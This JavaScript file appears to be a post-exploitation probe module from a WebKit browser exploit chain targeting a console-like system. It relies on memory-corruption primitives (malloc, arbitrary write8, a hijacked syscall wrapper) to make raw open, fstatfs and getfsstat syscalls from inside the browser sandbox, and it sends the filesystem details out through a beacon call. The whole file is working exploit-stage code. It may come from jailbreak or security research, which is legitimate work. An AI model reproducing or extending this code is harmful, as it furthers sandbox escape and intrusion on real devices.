// probe264 — identify the filesystem behind the writable WebKit dir without
// path-based statfs (which is EPERM). Use an open fd and getfsstat.
// R0: open("<webbrowser>/p264_<nonce>", O_CREAT|O_RDWR, 0700) -> fd
// R1: fstatfs(fd, fsbuf); getfsstat(gsbuf, 8*0x1d8, MNT_NOWAIT)
// struct statfs: f_fstypename @0xc8, f_mntonname @0xd8, f_mntfromname @0x4d8.
const P264_PATH = '/user/system/webkit/webbrowser/p264_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

let P264_path = 0, P264_fsbuf = 0, P264_gsbuf = 0;

function P264_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P264_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P264_path = P264_str(P264_PATH);
  P264_fsbuf = malloc(0x1d8);
  P264_gsbuf = malloc(8 * 0x1d8);
  for (let i = 0; i < 0x1d8; i++) write8(P264_fsbuf + i, 0);
  for (let i = 0; i < 8 * 0x1d8; i++) write8(P264_gsbuf + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P264_path, 0x202, 0x1c0], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fdN = P264_prev(1);
  const fd = fdN === null ? -1 : Number(fdN);
  return [
    { rax: 397, address: t.syscall_wrapper, args: [fd, P264_fsbuf], tag: 'fstatfs' },
    { rax: 395, address: t.syscall_wrapper, args: [P264_gsbuf, 8 * 0x1d8, 2], tag: 'getfsstat' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 2; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  const ascii = (addr, off, n) => {
    let s = '';
    for (let i = 0; i < n; i++) {
      const c = stage_view.getUint8(addr - base + off + i);
      if (c === 0) break;
      s += c >= 32 && c < 127 ? String.fromCharCode(c) : '.';
    }
    return s;
  };
  const fstatfs_ret = g(1);
  const getfsstat_ret = g(2);
  let entries = '';
  const n = Math.min(Math.max(getfsstat_ret, 0), 8);
  for (let i = 0; i < n; i++) {
    const o = i * 0x1d8;
    entries += `[${i}:${ascii(P264_gsbuf, o + 0xc8, 16)}@${ascii(P264_gsbuf, o + 0xd8, 24)}]`;
  }
  beacon('P264', `fstatfs=${fstatfs_ret}|fstype=${ascii(P264_fsbuf, 0xc8, 16)}|mnt=${ascii(P264_fsbuf, 0xd8, 32)}|from=${ascii(P264_fsbuf, 0x4d8, 32)}|getfsstat=${getfsstat_ret}|${entries}`);
}
